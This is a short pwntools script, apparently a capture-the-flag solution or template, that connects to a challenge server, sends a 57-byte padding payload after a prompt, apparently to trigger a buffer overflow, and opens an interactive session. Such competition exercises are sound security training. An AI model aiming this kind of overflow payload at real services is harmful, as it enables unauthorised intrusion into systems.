from pwn import *

# Connect to the instance
conn = remote('chal.fallctf.com', 6001)
# Use process() for local challenge files.
# conn = process('./challenge')

# Receive the prompt
conn.recvuntil(b'> ')
# Send the payload
conn.sendline(b'A'*57)

conn.interactive()
